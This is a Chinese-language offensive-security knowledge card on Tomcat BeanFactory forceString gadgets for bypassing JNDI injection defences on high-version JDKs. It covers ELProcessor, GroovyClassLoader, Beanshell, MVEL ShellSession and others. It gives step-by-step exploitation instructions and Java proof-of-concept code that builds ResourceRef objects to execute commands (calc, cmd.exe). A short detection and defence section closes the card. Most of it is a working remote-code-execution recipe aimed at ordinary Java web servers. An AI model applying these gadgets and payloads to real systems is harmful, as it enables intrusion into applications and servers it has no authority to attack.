---
id: web-java-deserialization-jndi-tomcat-beanfactory-gadget-catalog
title: Tomcat BeanFactory forceString 单参方法 gadget 选型：ELProcessor/GroovyShell/GroovyClassLoader/XStream/SnakeYAML/MVEL ShellSession/Beanshell
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: jndi-beanfactory-gadget-catalog
aliases:
- BeanFactory 任意方法调用
- forceString gadget 清单
- JNDI 高版本绕过 gadget
- GroovyClassLoader parseClass
- bsh.Interpreter eval
tags:
- java
- jndi
- tomcat
- beanfactory
- gadget
- high-version
- groovy
- mvel
- snakeyaml
- xstream
- beanshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V846
  verified_at: '2026-11-16T05:32:08+08:00'
  notes: 已对照原文与22张图逐图核对：高版本 JDK 本地 ObjectFactory 优先加载、BeanFactory 单实例实例化/forceString 建 Method Map/RefAddr 循环 invoke 多方法（图06/07/08/10 源码）、MLet 两请求失败与 TCCL 原因、WebappClassLoaderBase.addURL protected 与 IsolatedClassLoader.addURL(URL) 不可用（图11）、GroovyClassLoader recompile→parseClass @ASTTest（图12）、Beanshell ResourceRef 弹计算器（图13）、MVEL ShellSession#exec→PushContext#execute→MVEL.eval 的 CodeQL 断链与 isAdditionalTaintStep 补全（图02-10）、MemoryUserDatabaseFactory Tomcat8 getURI 远程 XML/写 tomcat-users.xml 与 Tomcat7 getInputStream 本地不存在才远程加载并写 webapps/ROOT（图14-22）均与原文一致。已修正两处：forceString 映射方向应为 属性名=方法名（原文代码 forced.put(param, method(propName))）；wiki 链接将 forceString 写成 forcestring 导致目标不存在，已改为 web-java-deserialization-jndi-tomcat-beanfactory-setter-forceString-removed。dedup_review 成立：与 web-java-deserialization-jndi-high-version-beanfactory-el（cos 0.9051）同机制，但本条为多 gadget 选型目录+各自 PoC+不可用路径分析；MemoryUserDatabaseFactory 主体已由既有 verified 卡覆盖（含 webapps/ROOT test.jsp 写入），跳过合理。未验证点：未复跑 RMI/LDAP PoC。
---

## 一句话结论

高版本 JDK 下用本地 Tomcat `org.apache.naming.factory.BeanFactory` 承载 JNDI 绕过时，`forceString` 能把 Reference 属性映射到目标类的任意 public 单 String 参数方法，且同一个实例可以按 RefAddr 顺序连续调用多个方法；因此 gadget 不限于 `ELProcessor#eval`——`GroovyShell#evaluate`、`GroovyClassLoader#parseClass`（编译期 @ASTTest）、`XStream#fromXML`、`SnakeYAML#load`、`MVEL` 的 `ShellSession#exec`、`bsh.Interpreter#eval` 都能借此执行命令，按目标 classpath 实际存在的类选型即可。

## 原理

- **为什么走本地工厂**：高版本 JDK 在 `decodeObject` 中会因 `factoryClassLocation` 非空且 `trustURLCodebase=false` 而拒绝远程 ObjectFactory；但 `getObjectFactoryFromReference` 会**先**从当前 ClassPath 加载 factoryName，本地有同名类就走本地，于是 Tomcat 自带的 BeanFactory 成为稳定入口。
- **BeanFactory 的四步逻辑**（`org.apache.naming.factory.BeanFactory#getObjectInstance`）：
  1. `ResourceRef.getClassName()` 取类名，用 `Thread.currentThread().getContextClassLoader()` 的 `loadClass` 加载；
  2. `beanClass.getConstructor().newInstance()` 实例化——**整个过程只实例化一次**；
  3. 读 `forceString` 属性，按 `,` 分割、按 `=` 拆成 `属性名=方法名`（左侧 RefAddr 属性名映射到右侧待调用方法名；无 `=` 时按 `setXxx` 处理），以 `Class[]{String.class}` 取得 `Method` 存入 Map；
  4. 遍历 Reference 所有 RefAddr（跳过 `factory/scope/auth/forceString/singleton`），对每个命中的属性执行 `method.invoke(bean, new Object[]{value})`——反射调用在循环里，**同一实例可调用多个方法**，也可借多次 setter 为实例属性赋值。
- **gadget 准入条件**：类有 public 无参构造；方法为 public；方法只有一个 String 类型参数。满足条件的危险方法即成为 JNDI 到 RCE 的最后一跳。
- **常见 gadget**：
  - `javax.el.ELProcessor#eval(String)`——Tomcat 8 引入，最常用（见独立卡）。
  - `groovy.lang.GroovyShell#evaluate(String)`——直接执行 Groovy 脚本。
  - `groovy.lang.GroovyClassLoader#parseClass(String)`——把字符串当 Groovy 源码编译，`@ASTTest` 注解代码在编译期执行；也可用 `addClasspath(String)` + `loadClass` 加载远程 groovy。
  - `com.thoughtworks.xstream.XStream#fromXML(String)`——XStream 反序列化链。
  - `org.yaml.snakeyaml.Yaml#load(String)`——SnakeYAML 反序列化（Spring Boot 常见依赖）。
  - `org.mvel2.MVEL#eval(String)`——2.0.17 中 Mvel 有 public 无参构造可直接用；高版本构造变 private 后改用 `org.mvel2.sh.ShellSession#exec(String)`（内部 `PushContext#execute` 调用 `MVEL.eval(args[0],...)`）。
  - `bsh.Interpreter#eval(String)`——Beanshell 解释执行。
  - `com.sun.glass.utils.NativeLibLoader#loadLibrary(String)`——加载本地 DLL，需先上传文件，局限大。
- **不可用路径**：`MLet#addURL/loadClass` 虽能加载远程类，但 BeanFactory 用 TCCL 加载类名，与 MLet 的类加载器不同，两请求“先加载再实例化”的套路失效；`WebappClassLoaderBase.addURL` 是 protected，`IsolatedClassLoader.addURL(URL)` 参数不是 String，均不满足 forceString 条件；JDK `ScriptEngine#eval` 需要两个参数，也无法直接调用。
- **多方法调用的用法**：如 `forceString=b=addURL,c=loadClass` 配合属性 `b=http://.../`、`c=Blue`，在同一个 MLet 实例上连续 addURL、loadClass（受上述 TCCL 限制，仅作能力说明）。

## 触发条件

- 目标 JDK 8u191+ 等高版本（远程 codebase 受限），但应用仍会处理攻击者可控的 JNDI lookup（LDAP/RMI）。
- 目标 ClassPath 存在 Tomcat catalina（提供 BeanFactory）以及至少一个上表 gadget 类（EL 由 Tomcat 8 提供；Groovy/MVEL/XStream/SnakeYAML/Beanshell 视应用依赖）。
- factoryClassLocation 置空，使本地工厂路径生效。

## 利用步骤

1. 探测/枚举目标 classpath：Tomcat 版本（ELProcessor）、是否引入 groovy/mvel/snakeyaml/xstream/beanshell。
2. 构造 `ResourceRef`：className 为 gadget 类，factory 为 `org.apache.naming.factory.BeanFactory`，`forceString` 映射到目标方法，属性值放表达式/脚本/XML。
3. 在 LDAP/RMI 服务返回该 Reference，诱导目标 lookup。
4. BeanFactory 本地实例化 gadget 并反射调用，命令执行；失败则换下一个 gadget。

## PoC

GroovyClassLoader 编译执行（Tomcat + groovy）：

```java
ResourceRef ref = new ResourceRef("groovy.lang.GroovyClassLoader", null, "", "", true,
        "org.apache.naming.factory.BeanFactory", null);
ref.add(new StringRefAddr("forceString", "x=parseClass"));
String script = "@groovy.transform.ASTTest(value={\n" +
        "    assert java.lang.Runtime.getRuntime().exec(\"calc\")\n" +
        "})\n" +
        "def x\n";
ref.add(new StringRefAddr("x", script));
```

Beanshell：

```java
ResourceRef ref = new ResourceRef("bsh.Interpreter", null, "", "", true,
        "org.apache.naming.factory.BeanFactory", null);
ref.add(new StringRefAddr("forceString", "a=eval"));
ref.add(new StringRefAddr("a", "exec(\"cmd.exe /c calc.exe\")"));
```

MVEL 高版本（ShellSession 间接调用 MVEL.eval）：

```java
new ResourceRef("org.mvel2.sh.ShellSession", null, "", "", true,
        "org.apache.naming.factory.BeanFactory", null);
// forceString=x=exec; x=<MVEL 表达式>
```

## 变体与关联

- BeanFactory + ELProcessor 的基础链路与 `factoryClassLocation=null` 前提见 [[web-java-deserialization-jndi-high-version-beanfactory-el]]。
- Tomcat 8.5.79+ 移除 forceString 后仍可按 RefAddr 名反射 setter 的利用见 [[web-java-deserialization-jndi-tomcat-beanfactory-setter-forceString-removed]]。
- 其它本地 ObjectFactory 绕过：[[web-java-deserialization-jndi-tomcat-memoryuserdatabasefactory-pathname-write]]（MemoryUserDatabaseFactory 读远端 XML/写 jsp）、[[web-java-deserialization-jndi-tomcat-resourcefactory-jdbc-bypass]]。
- MVEL ShellSession 在其它入口的利用见 [[web-java-expression-mvel-weaver-outter-encryptclass-shellsession-rce]]；Groovy `@ASTTest` 编译期执行原理见 [[binary-pwn-sandbox-escape-groovy-asttest-compiletime-assert]]。
- 挖掘同类方法调用的 CodeQL 思路：以"public 单 String 参数方法→命令执行 sink"做污点追踪，注意 `System.arraycopy` 等未建模方法会断链，需 `isAdditionalTaintStep` 补传播。

## 检测与防御

- 在安全策略/自定义 ObjectFactory 白名单中禁用 BeanFactory、DataSourceFactory 等本地工厂；升级 JDK 并开启 trustURLCodebase=false 的同时，限制 JNDI 协议出站。
- 清理不必要的高危依赖（groovy、mvel、xstream、snakeyaml、beanshell），或确认其版本不存在可执行链。
- 检测：LDAP/RMI 响应中出现 `org.apache.naming.factory.BeanFactory` 与 `forceString`；异常 JNDI 请求后进程拉起 calc/cmd/powershell；groovy/mvel 相关类被动态编译加载。
